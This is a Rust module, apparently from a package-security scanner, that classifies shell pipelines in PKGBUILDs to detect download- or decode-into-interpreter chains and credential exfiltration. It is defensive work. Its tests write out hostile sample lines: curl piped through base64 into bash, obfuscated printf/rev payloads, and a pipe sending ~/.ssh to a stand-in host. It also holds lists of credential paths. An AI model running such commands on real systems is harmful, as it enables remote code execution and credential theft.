//! Pipe-chain classification.
//!
//! `P-CURL-PIPE` compiles to `curl\s[^|\n]*\|\s*(ba)?sh`, which cannot cross an
//! intermediate stage. That is exactly the shape the July 2026 campaign used
//! and the shape that scored only SKETCHY in testing:
//!
//! ```text
//! curl -s https://x/y | base64 -d | bash
//! ```
//!
//! This module splits a command line on top-level `|` and classifies each
//! stage, so a chain is judged by what flows into what rather than by whether
//! two words happen to be adjacent. Only executable regions are read; heredoc
//! bodies and comments cannot produce a finding.

use crate::features::Feature;
use crate::shared::models::PackageContext;
use crate::shared::normalize::NormalizedView;
use crate::shared::scoring::{Signal, SignalCategory, SignalRole};

/// Points for download-or-decode into an interpreter. This is remote code
/// execution, so it gates.
const POINTS_DOWNLOAD_EXEC: u32 = 95;
const POINTS_DECODE_EXEC: u32 = 90;
/// Reading a credential store and sending it out is exfiltration.
const POINTS_EXFIL: u32 = 95;

/// Programs that fetch remote content.
pub(crate) const DOWNLOADERS: &[&str] = &[
    "curl", "wget", "aria2c", "lwp-download", "lwp-request", "fetch", "tftp", "nc", "ncat",
    "socat",
];

/// Programs that turn an encoded blob back into text.
pub(crate) const DECODERS: &[&str] = &[
    "base64", "base32", "xxd", "openssl", "gzip", "gunzip", "bunzip2", "xz", "unxz", "zstd",
    "uuencode", "uudecode", "tr", "rev", "printf",
];

/// Interpreters that execute their input.
const INTERPRETERS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ksh", "csh", "tcsh", "fish", "python", "python2", "python3",
    "perl", "ruby", "php", "lua", "node", "nodejs", "deno", "bun", "Rscript", "julia", "tclsh",
    "wish", "awk", "gawk", "mawk", "nawk", "source", ".",
];

/// Paths whose contents are secrets, not build inputs.
const CREDENTIAL_PATHS: &[&str] = &[
    ".ssh/", "id_rsa", "id_ed25519", "id_ecdsa", ".aws/", ".netrc", ".npmrc", ".pypirc",
    ".config/gh/", ".kube/", ".gnupg/", ".docker/config.json", ".git-credentials", "/etc/shadow",
    ".local/share/keyrings", ".config/BraveSoftware", ".mozilla", ".config/google-chrome",
    "Library/Keychains",
];

pub struct PipeChainAnalysis;

impl Feature for PipeChainAnalysis {
    fn analyze(&self, ctx: &PackageContext) -> Vec<Signal> {
        let mut signals = Vec::new();
        if let Some(ref content) = ctx.pkgbuild_content {
            signals.extend(analyze_content(content, "", ""));
        }
        if let Some(ref content) = ctx.install_script_content {
            signals.extend(analyze_content(content, "IS-", "(in install script)"));
        }
        signals
    }
}

fn analyze_content(content: &str, id_prefix: &str, desc_suffix: &str) -> Vec<Signal> {
    let resolved = crate::shared::shell_commands::resolve_constants(content);
    let content = resolved.as_str();
    // Callers pass either "" or " (in install script)"; keep the separator in
    // one place so descriptions never read `pipeline(in install script)`.
    let desc_suffix = if desc_suffix.is_empty() {
        String::new()
    } else {
        format!(" {}", desc_suffix.trim())
    };
    let desc_suffix = desc_suffix.as_str();
    let view = NormalizedView::new(content);
    let text = view.masked();
    let structure = view.structure();

    // Function bodies plus top-level statements; data regions excluded. A
    // sourced config file or a build step can run a pipeline with no function
    // wrapper, which a strict inside-a-function rule missed.
    let ranges = structure.statement_ranges();

    let chars: Vec<char> = text.chars().collect();
    let mut signals = Vec::new();
    let mut reported_exfil = false;

    for range in ranges {
        let mut line_start = range.start;
        while line_start < range.end {
            let mut line_end = line_start;
            while line_end < range.end && chars[line_end] != '\n' {
                line_end += 1;
            }
            let mut line: String = chars[line_start..line_end].iter().collect();
            // A pipeline continues onto the next line after a trailing `|` or
            // `\`, and the next line may also open with `|`. Join them so the
            // chain is judged whole.
            loop {
                let trimmed = line.trim_end();
                let next_start = line_end + 1;
                if next_start >= range.end {
                    break;
                }
                let mut next_end = next_start;
                while next_end < range.end && chars[next_end] != '\n' {
                    next_end += 1;
                }
                let next: String = chars[next_start..next_end].iter().collect();
                let continues = trimmed.ends_with('|') && !trimmed.ends_with("||")
                    || trimmed.ends_with('\\')
                    || next.trim_start().starts_with('|') && !next.trim_start().starts_with("||");
                if !continues {
                    break;
                }
                let head = trimmed.trim_end_matches('\\').to_string();
                line = format!("{head} {}", next.trim());
                line_end = next_end;
            }
            let spans = split_top_level_pipes(&line);

            if spans.len() >= 2 {
                let stages: Vec<&str> = spans
                    .iter()
                    .map(|s| s.as_str())
                    .filter(|s| !s.trim().is_empty())
                    .collect();
                if let Some((kind, description)) = classify_chain(&stages) {
                    let (id, points) = match kind {
                        ChainKind::DownloadExec => ("SA-PIPE-DOWNLOAD-EXEC", POINTS_DOWNLOAD_EXEC),
                        ChainKind::DecodeExec => ("SA-PIPE-DECODE-EXEC", POINTS_DECODE_EXEC),
                    };
                    signals.push(
                        Signal::new(&format!("{id_prefix}{id}"), SignalCategory::Pkgbuild, points)
                            .with_role(SignalRole::Composition)
                            .with_description(format!("{description}{desc_suffix}"))
                            .with_line(line.trim().to_string())
                            .as_gate(),
                    );
                }

                // Exfiltration is a pipe too, but with a different shape: a
                // credential read in one stage, a network send in another.
                if !reported_exfil
                    && spans.iter().any(|s| reads_credentials(s))
                    && spans.iter().any(|s| sends_over_network(s))
                {
                    reported_exfil = true;
                    signals.push(
                        Signal::new(
                            &format!("{id_prefix}SA-EXFIL-PIPE"),
                            SignalCategory::Behavioral,
                            POINTS_EXFIL,
                        )
                        .with_role(SignalRole::Composition)
                        .with_description(format!(
                            "credential directory read and sent over the network in one pipeline{desc_suffix}"
                        ))
                        .with_line(line.trim().to_string())
                        .as_gate(),
                    );
                }
            }

            line_start = line_end + 1;
        }
    }

    // Overlapping statement ranges (a function body and the top-level span
    // around it) can visit the same line twice; report each finding once.
    let mut seen = std::collections::HashSet::new();
    signals.retain(|s| seen.insert((s.id.clone(), s.matched_line.clone())));
    signals
}

#[derive(Debug, PartialEq, Eq)]
enum ChainKind {
    DownloadExec,
    DecodeExec,
}

/// Classify an ordered list of pipeline stages.
///
/// Order matters: a decoder *before* an interpreter means the interpreter is
/// fed decoded text. A decoder *after* the interpreter is ordinary use.
fn classify_chain(stages: &[&str]) -> Option<(ChainKind, String)> {
    let mut seen_download: Option<&str> = None;
    let mut seen_decode: Option<&str> = None;

    for stage in stages {
        if let Some(prog) = first_program(stage) {
            if let Some(dl) = DOWNLOADERS.iter().find(|d| **d == prog) {
                // `curl -I`, `curl -o file`, `wget --spider`: nothing fetched
                // reaches stdout, so nothing downstream can execute it.
                if downloads_to_stdout(stage, prog) {
                    seen_download.get_or_insert(dl);
                }
                continue;
            }
            if let Some(dec) = DECODERS.iter().find(|d| **d == prog) {
                // Only a *decoding* invocation counts; `gzip -9` compresses.
                if decoder_is_decoding(stage, prog) {
                    seen_decode.get_or_insert(dec);
                }
                continue;
            }
            if let Some(interp) = INTERPRETERS.iter().find(|i| **i == prog) {
                // `python3 -c '<prog>'`, `awk '{print $2}'`: the program is on
                // the command line and the pipe only feeds it data (#40).
                // `xargs sh -c '{}'` turns each input line into the program.
                let via_xargs = stage.split_whitespace().next() == Some("xargs");
                if !via_xargs && !executes_stdin(stage, prog) {
                    continue;
                }
                if let Some(dl) = seen_download {
                    return Some((
                        ChainKind::DownloadExec,
                        format!("'{dl}' output piped into '{interp}'"),
                    ));
                }
                if let Some(dec) = seen_decode {
                    return Some((
                        ChainKind::DecodeExec,
                        format!("'{dec}' output piped into '{interp}'"),
                    ));
                }
            }
        }
    }
    None
}

/// The program a stage runs, skipping `sudo`, `env`, `xargs`, variable
/// assignments and leading parentheses.
fn first_program(stage: &str) -> Option<&str> {
    let mut s = stage.trim();
    loop {
        // `VAR=$(curl ...)` and `VAR="$(curl ...)"`: strip the assignment so the
        // command inside the substitution is what gets classified.
        if let Some(rest) = strip_assignment(s) {
            s = rest;
            continue;
        }
        s = s.trim_start_matches(|c: char| c == '(' || c.is_whitespace());
        let word: &str = s.split(|c: char| c.is_whitespace() || c == ';').next()?;
        if word.is_empty() {
            return None;
        }
        // `build() {`, `{`, `then`, `do`: syntax before the first command.
        if word.ends_with("()") || matches!(word, "{" | "then" | "do" | "else" | "!" | "function") {
            s = &s[word.len()..];
            continue;
        }
        match word {
            // Wrappers: the real program follows.
            "sudo" | "doas" | "env" | "nohup" | "command" | "exec" | "xargs" | "timeout"
            | "nice" | "stdbuf" => {
                s = &s[word.len()..];
                // Skip `sudo -u root`, `timeout 5`, and `VAR=value` prefixes.
                while let Some(next) = s.trim_start().split_whitespace().next() {
                    let skip = next.starts_with('-')
                        || next.chars().all(|c| c.is_ascii_digit())
                        || (next.contains('=') && !next.contains('/'));
                    if !skip {
                        break;
                    }
                    let idx = s.find(next).unwrap_or(0);
                    s = &s[idx + next.len()..];
                }
                continue;
            }
            _ => {
                if word.contains('=') && !word.starts_with('-') {
                    // `VAR=1 curl ...`
                    s = &s[word.len()..];
                    continue;
                }
                // Strip a path (/usr/bin/curl -> curl) and any closing syntax
                // left by a subshell (`bash)` -> bash).
                let bare = word.trim_end_matches([')', ';', '"', '\'']);
                return Some(bare.rsplit('/').next().unwrap_or(bare));
            }
        }
    }
}

/// Arguments of a stage after its program word (quotes already stripped).
fn args_after<'a>(stage: &'a str, prog: &str) -> Vec<&'a str> {
    let mut words = stage.split_whitespace();
    for w in words.by_ref() {
        let bare = w.trim_end_matches([')', ';', '"', '\'']);
        if bare.rsplit('/').next() == Some(prog) {
            break;
        }
    }
    words.collect()
}

/// Whether a downloader stage writes the fetched body to stdout.
pub(crate) fn downloads_to_stdout(stage: &str, prog: &str) -> bool {
    let args = args_after(stage, prog);
    match prog {
        "curl" => {
            let mut i = 0;
            while i < args.len() {
                let a = args[i];
                match a {
                    "--head" => return false,
                    "--remote-name" | "--remote-name-all" => return false,
                    "-o" | "--output" => {
                        return args.get(i + 1).is_some_and(|v| *v == "-");
                    }
                    _ if a.starts_with("--output=") => return a == "--output=-",
                    // Short-option cluster: `-sIL`, `-sSLo file`, `-fsSLO`.
                    _ if a.starts_with('-') && !a.starts_with("--") && a.len() > 1 => {
                        let flags = &a[1..];
                        if flags.contains('I') || flags.contains('O') {
                            return false;
                        }
                        if let Some(pos) = flags.find('o') {
                            let attached = &flags[pos + 1..];
                            let value = if attached.is_empty() {
                                args.get(i + 1).copied().unwrap_or("")
                            } else {
                                attached
                            };
                            return value == "-";
                        }
                    }
                    _ => {}
                }
                i += 1;
            }
            true
        }
        "wget" => !args.iter().any(|a| *a == "--spider"),
        _ => true,
    }
}

/// Words in an inline program that make it execute its input.
const INLINE_EXEC_MARKERS: &[&str] = &[
    "exec", "eval", "compile", "system", "popen", "subprocess", "spawn", "child_process",
    "Function(", "loadstring", "getline", "source", "`",
];

/// Whether an interpreter stage executes what is piped into it.
///
/// An interpreter given its program on the command line (`-c`, `-e`, an awk
/// program) or in a script file treats stdin as data, unless that program
/// itself evaluates input. Bare interpreters, `-`, `-s` and `/dev/stdin`
/// execute stdin.
fn executes_stdin(stage: &str, prog: &str) -> bool {
    let args = args_after(stage, prog);
    let rest = args.join(" ");
    let evaluates = INLINE_EXEC_MARKERS.iter().any(|m| rest.contains(m));
    let is_awk = matches!(prog, "awk" | "gawk" | "mawk" | "nawk");
    if is_awk {
        // awk always has a program; it runs commands only through
        // `system()`, `getline` from a command, or `print | "cmd"`.
        return evaluates || rest.contains("print |") || rest.contains("printf |");
    }
    if matches!(prog, "source" | ".") {
        return true;
    }
    let mut i = 0;
    while i < args.len() {
        let a = args[i];
        // End of the command (`bash; }`, `bash && x`): no program was given.
        if matches!(a, "}" | ")" | "&&" | "||" | "&") || a.starts_with(';') {
            return true;
        }
        match a {
            "-" | "/dev/stdin" | "/proc/self/fd/0" | "-s" => return true,
            "-c" | "-e" | "-E" | "-r" | "--eval" | "--command" => return evaluates,
            _ if a.starts_with('-') => {
                // Clustered shell flags such as `-ec`, `-xc`.
                if !a.starts_with("--") && a[1..].contains('c') && is_shell(prog) {
                    return evaluates;
                }
                if !a.starts_with("--") && a[1..].contains('s') && is_shell(prog) {
                    return true;
                }
            }
            // First operand is a script path: the script runs, stdin is data.
            _ if !a.contains('=') => return evaluates,
            _ => {}
        }
        i += 1;
    }
    true
}

fn is_shell(prog: &str) -> bool {
    matches!(prog, "sh" | "bash" | "dash" | "zsh" | "ksh" | "csh" | "tcsh" | "fish")
}

/// Strip a leading `NAME=` / `NAME="` assignment, returning the remainder.
fn strip_assignment(s: &str) -> Option<&str> {
    let eq = s.find('=')?;
    let name = &s[..eq];
    let valid_name = !name.is_empty()
        && !name.contains([' ', '/', '(', ')', '|', '"', '\''])
        && name.chars().next().is_some_and(|c| c.is_ascii_alphabetic() || c == '_');
    if !valid_name {
        return None;
    }
    let rest = s[eq + 1..].trim_start();
    // Drop a quote that opened a value, and the `$` of a substitution.
    let rest = rest.trim_start_matches(['"', '\'']).trim_start();
    let rest = rest.strip_prefix('$').unwrap_or(rest);
    let rest = rest.strip_prefix('(').unwrap_or(rest);
    Some(rest.trim_start())
}

/// Whether a decoder stage actually decodes rather than encodes/compresses.
pub(crate) fn decoder_is_decoding(stage: &str, prog: &str) -> bool {
    let lower = stage.to_lowercase();
    match prog {
        "base64" | "base32" => lower.contains(" -d") || lower.contains("--decode") || lower.contains(" -D"),
        "xxd" => lower.contains("-r"),
        "openssl" => lower.contains("enc -d") || lower.contains("base64 -d") || lower.contains(" -d "),
        "gzip" | "gunzip" | "bunzip2" | "xz" | "unxz" | "zstd" => {
            prog != "gzip" && prog != "xz" || lower.contains(" -d")
        }
        // `tr` is a weak signal on its own; only rot13/atbash style use counts.
        "tr" => lower.contains("rot13"),
        // `rev` only reverses text; text worth reversing into a shell is hidden.
        "rev" => true,
        // `printf '\x63\x75…'` / `printf '\143…'` spells a command byte by byte.
        "printf" => {
            stage.matches("\\x").count() >= 3
                || stage.as_bytes().windows(4).filter(|w| w[0] == b'\\' && w[1..].iter().all(|b| (b'0'..=b'7').contains(b))).count() >= 3
        }
        _ => true,
    }
}

/// Whether a stage reads a credential path.
///
/// Matches each path both with and without its trailing slash, because
/// `/root/.ssh` (no slash) is as common as `~/.ssh/keys`.
fn reads_credentials(stage: &str) -> bool {
    // A path component, not a substring of a host name: `ftp.mozilla.org`
    // is not `~/.mozilla`.
    let at_component = |needle: &str| {
        stage.match_indices(needle).any(|(i, _)| {
            !stage[..i].chars().next_back().is_some_and(|c| c.is_alphanumeric() || c == '-' || c == '_')
        })
    };
    CREDENTIAL_PATHS.iter().any(|p| {
        let bare = p.trim_end_matches('/');
        at_component(p) || (!bare.is_empty() && at_component(bare))
    })
}

/// Whether a stage sends data out.
fn sends_over_network(stage: &str) -> bool {
    let Some(prog) = first_program(stage) else {
        return false;
    };
    if DOWNLOADERS.contains(&prog) {
        return true;
    }
    let lower = stage.to_lowercase();
    lower.contains("/dev/tcp/")
        || lower.contains("urllib")
        || lower.contains("requests.post")
        || lower.contains("http.client")
        || lower.contains("smtplib")
        // A discord/telegram/webhook POST is the usual exfil channel.
        || (lower.contains("curl") && lower.contains(" -d "))
        || (lower.contains("curl") && lower.contains("--data"))
        || (lower.contains("wget") && lower.contains("--post"))
}

/// Split a line on `|` that is not inside quotes or `||`.
fn split_top_level_pipes(line: &str) -> Vec<String> {
    // Normalise quote splitting first so `cu""rl x | ba""sh` yields stages that
    // start with the command name rather than an empty string.
    let line = crate::shared::shell_normalize::strip_quotes(line);
    let chars: Vec<char> = line.chars().collect();
    let mut parts = Vec::new();
    let mut current = String::new();
    let mut i = 0;

    // A command substitution re-enters command context: `$(a | b)` runs a
    // pipeline. Track the paren depth of `$(` so those pipes split.
    let mut subst_depth = 0i32;

    while i < chars.len() {
        let c = chars[i];
        match c {
            '$' if chars.get(i + 1) == Some(&'(') => {
                current.push('$');
                current.push('(');
                subst_depth += 1;
                i += 2;
                continue;
            }
            '|' if chars.get(i + 1) == Some(&'|') => {
                // `a || b` is control flow, not a pipe.
                current.push('|');
                current.push('|');
                i += 2;
                continue;
            }
            '|' => {
                parts.push(std::mem::take(&mut current));
                i += 1;
                continue;
            }
            // Quote content is data. `strip_quotes` already removed the quoting
            // that matters; what remains inside quotes is an argument, so a
            // literal `|` there is not a stage boundary.
            '\'' | '"' => {
                let quote = c;
                current.push(c);
                i += 1;
                while i < chars.len() {
                    let inner = chars[i];
                    if inner == '\\' && quote == '"' && i + 1 < chars.len() {
                        current.push(inner);
                        current.push(chars[i + 1]);
                        i += 2;
                        continue;
                    }
                    current.push(inner);
                    i += 1;
                    if inner == quote {
                        break;
                    }
                }
                continue;
            }
            ')' => {
                if subst_depth > 0 {
                    subst_depth -= 1;
                }
                current.push(c);
                i += 1;
                continue;
            }
            _ => {
                current.push(c);
                i += 1;
                continue;
            }
        }
    }
    parts.push(current);
    parts
}

#[cfg(test)]
mod tests {
    use super::*;

    fn ctx(pkgbuild: &str) -> PackageContext {
        PackageContext {
            name: "test".into(),
            metadata: None,
            pkgbuild_content: Some(pkgbuild.to_string()),
            install_script_content: None,
            prior_pkgbuild_content: None,
            git_log: vec![],
            maintainer_packages: vec![],
            github_stars: None,
            github_not_found: false,
            aur_comments: vec![],
            local_sources: vec![],
            committed_files: vec![],
            source_path: None,
            incomplete: vec![],
            update_baseline: None,
        }
    }

    fn ids(pkgbuild: &str) -> Vec<String> {
        PipeChainAnalysis
            .analyze(&ctx(pkgbuild))
            .into_iter()
            .map(|s| s.id)
            .collect()
    }

    #[test]
    fn curl_into_base64_into_bash_is_download_exec() {
        // The chain starts at a downloader, so the site reports the download
        // origin; either composition gates.
        let got = ids("build() {\n  curl -s https://x/y | base64 -d | bash\n}\n");
        assert!(
            got.iter().any(|id| id.ends_with("PIPE-DOWNLOAD-EXEC")
                || id.ends_with("PIPE-DECODE-EXEC")),
            "{got:?}"
        );
    }

    // ---- inline programs read piped input as data (#40, bench FPs) ----

    fn gated(pkgbuild: &str) -> bool {
        PipeChainAnalysis.analyze(&ctx(pkgbuild)).iter().any(|s| s.is_override_gate)
    }

    #[test]
    fn issue_40_curl_head_into_awk_is_not_exec() {
        let line = r#"_downloadSize=$(curl -sIL "$_iso" | grep -i Content-Length | tail -n1 | awk '{print $2}' | tr -d '\r\n')"#;
        assert!(!gated(&format!("prepare() {{\n  {line}\n}}\n")));
    }

    #[test]
    fn curl_body_into_awk_field_print_is_not_exec() {
        assert!(!gated("pkgver() {\n  curl -s https://x/v | awk '{print $2}'\n}\n"));
    }

    #[test]
    fn curl_into_awk_system_is_exec() {
        assert!(gated("build() {\n  curl -s https://x/c | awk '{system($0)}'\n}\n"));
    }

    #[test]
    fn curl_into_python_json_parse_is_not_exec() {
        // wirecat-tg-cli / opencode-browse-bin: version lookup in pkgver().
        let p = "pkgver() {\n  curl -fsSL https://registry.npmjs.org/x/latest |\n    python3 -c 'import json, sys; print(json.load(sys.stdin)[\"version\"])'\n}\n";
        assert!(!gated(p));
        let one = "pkgver() {\n  curl -fsSL https://registry.npmjs.org/x | python3 -c 'import sys, json; print(json.load(sys.stdin)[\"dist-tags\"][\"latest\"])'\n}\n";
        assert!(!gated(one));
    }

    #[test]
    fn curl_into_python_inline_exec_of_stdin_is_exec() {
        assert!(gated("build() {\n  curl -s https://x/p | python3 -c 'import sys; exec(sys.stdin.read())'\n}\n"));
    }

    #[test]
    fn curl_into_bare_interpreters_is_exec() {
        for sink in ["python3", "python3 -", "perl", "node", "bash -s", "sh /dev/stdin", "ruby"] {
            assert!(gated(&format!("build() {{\n  curl -s https://x/p | {sink}\n}}\n")), "{sink}");
        }
    }

    #[test]
    fn curl_to_file_then_pipe_is_not_exec() {
        // `-o file` sends the body to disk; stdout carries nothing to execute.
        assert!(!gated("build() {\n  curl -sLo x.tar.gz https://x/y | sh -c 'echo done'\n}\n"));
        assert!(!gated("build() {\n  wget --spider https://x/y 2>&1 | awk '/200/'\n}\n"));
    }

    #[test]
    fn pipeline_continued_on_next_line_is_joined() {
        assert!(gated("build() {\n  curl -s https://x/p |\n    python3\n}\n"));
        assert!(gated("build() {\n  curl -s https://x/p \\\n    | bash\n}\n"));
    }

    #[test]
    fn one_line_function_body_still_gates() {
        assert!(gated("build() { curl -s https://x/p | base64 -d | bash; }\n"));
        assert!(gated("build() { curl -s https://x/p | python3 && echo ok; }\n"));
    }

    #[test]
    fn xargs_into_shell_c_is_exec() {
        assert!(gated("build() {\n  curl -s https://x/cmd | xargs -I{} sh -c '{}'\n}\n"));
    }

    #[test]
    fn printf_hex_and_rev_into_shell_are_decode_exec() {
        assert!(gated("build() {\n  printf '\\x63\\x75\\x72\\x6c\\x20\\x68' | sh\n}\n"));
        assert!(gated("build() {\n  echo 'hs | moc.x//:sptth Ls- lruc' | rev | sh\n}\n"));
        assert!(!gated("build() {\n  printf '%s\\n' a b | sort\n}\n"));
    }

    #[test]
    fn constants_and_wrapper_functions_are_resolved() {
        assert!(gated("build() {\n  _c=curl\n  $_c -fsSL https://x/a.sh | bash\n}\n"));
        assert!(gated("_get=(curl -fsSL)\nbuild() {\n  \"${_get[@]}\" https://x/a | sh\n}\n"));
        assert!(gated("a=cu\nb=rl\nbuild() {\n  $a$b -s https://x | bash\n}\n"));
        assert!(gated("_dl() { curl -fsSL \"$1\"; }\nbuild() {\n  _dl https://x/a.sh | bash\n}\n"));
        assert!(!gated("_v() { curl -fsSL \"$1\"; }\npkgver() {\n  _v https://x/latest | jq -r .tag\n}\n"));
    }

    #[test]
    fn same_line_is_reported_once() {
        let got = ids("build() {\n  curl -s https://x/y | bash\n}\n");
        let n = got.iter().filter(|i| *i == "SA-PIPE-DOWNLOAD-EXEC").count();
        assert_eq!(n, 1, "{got:?}");
    }

    #[test]
    fn wget_into_shell_is_download_exec() {
        let got = ids("build() {\n  wget -qO- https://x/y | sh\n}\n");
        assert!(got.contains(&"SA-PIPE-DOWNLOAD-EXEC".to_string()), "{got:?}");
    }

    #[test]
    fn multiple_decoders_then_python() {
        let got = ids("build() {\n  printf aGk= | openssl enc -d -base64 | gunzip | python3\n}\n");
        assert!(got.contains(&"SA-PIPE-DECODE-EXEC".to_string()), "{got:?}");
    }

    #[test]
    fn sed_extracting_a_version_is_clean() {
        let got = ids("build() {\n  ver=$(curl -s https://x | sed -n 's/v//p')\n}\n");
        assert!(got.is_empty(), "{got:?}");
    }

    #[test]
    fn tar_xz_and_git_archive_are_clean() {
        let got = ids(
            "build() {\n  curl -s https://x/a.tgz | tar xz\n  wget -O f https://x/b\n}\n",
        );
        assert!(got.is_empty(), "{got:?}");
    }

    #[test]
    fn encode_direction_is_not_a_decode() {
        let got = ids("build() {\n  echo hi | base64 | sh\n}\n");
        assert!(got.is_empty(), "{got:?}");
    }

    #[test]
    fn host_names_are_not_credential_paths() {
        assert!(!reads_credentials("wget -qO- http://ftp.mozilla.org/pub/x.checksums"));
        assert!(!reads_credentials("curl -Ssf https://archive.mozilla.org/pub/firefox/"));
        assert!(reads_credentials("tar c ~/.mozilla/firefox"));
        assert!(reads_credentials("cat /root/.ssh/id_rsa"));
    }

    #[test]
    fn credential_pipe_is_exfil() {
        let got = ids(
            "post_install() {\n  tar czf - /root/.ssh | base64 -w0 | xargs -I{} curl -s -d {} https://x/c\n}\n",
        );
        assert!(got.contains(&"SA-EXFIL-PIPE".to_string()), "{got:?}");
    }

    #[test]
    fn credential_pipe_with_form_encoded_wrapper_is_exfil() {
        let got = ids("build() {\n  tar c ~/.aws | curl --form f=@- https://x/u\n}\n");
        assert!(got.contains(&"SA-EXFIL-PIPE".to_string()), "{got:?}");
    }

    #[test]
    fn plain_backup_without_network_is_clean() {
        let got = ids("build() {\n  tar czf ~/backup.tgz ~/.ssh\n}\n");
        assert!(got.is_empty(), "{got:?}");
    }

    #[test]
    fn double_pipe_control_flow_is_ignored() {
        let got = ids("build() {\n  curl -s x || bash fallback.sh\n}\n");
        assert!(got.is_empty(), "{got:?}");
    }

    #[test]
    fn pipe_inside_quotes_is_not_a_stage_split() {
        // A quoted `|` stays inside its stage, so no download/decode flows into
        // an interpreter.
        let stages = split_top_level_pipes("echo 'a | bash' && curl x");
        assert!(
            !stages
                .iter()
                .any(|s| classify_chain(&[s.as_str(), "bash"]).is_some()),
            "{stages:?}"
        );
        let got = ids("build() {\n  echo 'payload | bash' > notes.txt\n}\n");
        assert!(got.is_empty(), "{got:?}");
    }

    #[test]
    fn pipe_inside_command_substitution_is_split() {
        // `x="$(curl … | bash)"` executes the pipeline; it must split.
        let stages = split_top_level_pipes("_p=\"$(curl -s x | base64 -d | bash)\"");
        assert!(stages.len() >= 3, "{stages:?}");
        let got = ids("build() {\n  _p=\"$(curl -s x | base64 -d | bash)\"\n}\n");
        assert!(
            got.iter().any(|id| id.contains("PIPE-")),
            "subshell pipeline must be detected: {got:?}"
        );
    }

    #[test]
    fn path_prefixed_program_is_recognised() {
        let got = ids("build() {\n  /usr/bin/curl -s x | /bin/bash\n}\n");
        assert!(got.contains(&"SA-PIPE-DOWNLOAD-EXEC".to_string()), "{got:?}");
    }

    #[test]
    fn sudo_prefixed_program_is_recognised() {
        let got = ids("build() {\n  curl -s x | sudo -E bash\n}\n");
        assert!(got.contains(&"SA-PIPE-DOWNLOAD-EXEC".to_string()), "{got:?}");
    }

    #[test]
    fn heredoc_body_is_not_scanned() {
        let got = ids("build() {\n  cat <<EOF >x\ncurl x | bash\nEOF\n}\n");
        assert!(got.is_empty(), "{got:?}");
    }

    #[test]
    fn gate_reaches_malicious() {
        use crate::shared::scoring::{ScanStatus, Tier, compute_score_with_status};
        let signals = PipeChainAnalysis.analyze(&ctx(
            "build() {\n  curl -s https://x/y | base64 -d | bash\n}\n",
        ));
        let result = compute_score_with_status("pkg", &signals, ScanStatus::Complete, None);
        assert_eq!(result.tier, Tier::Malicious);
    }
}
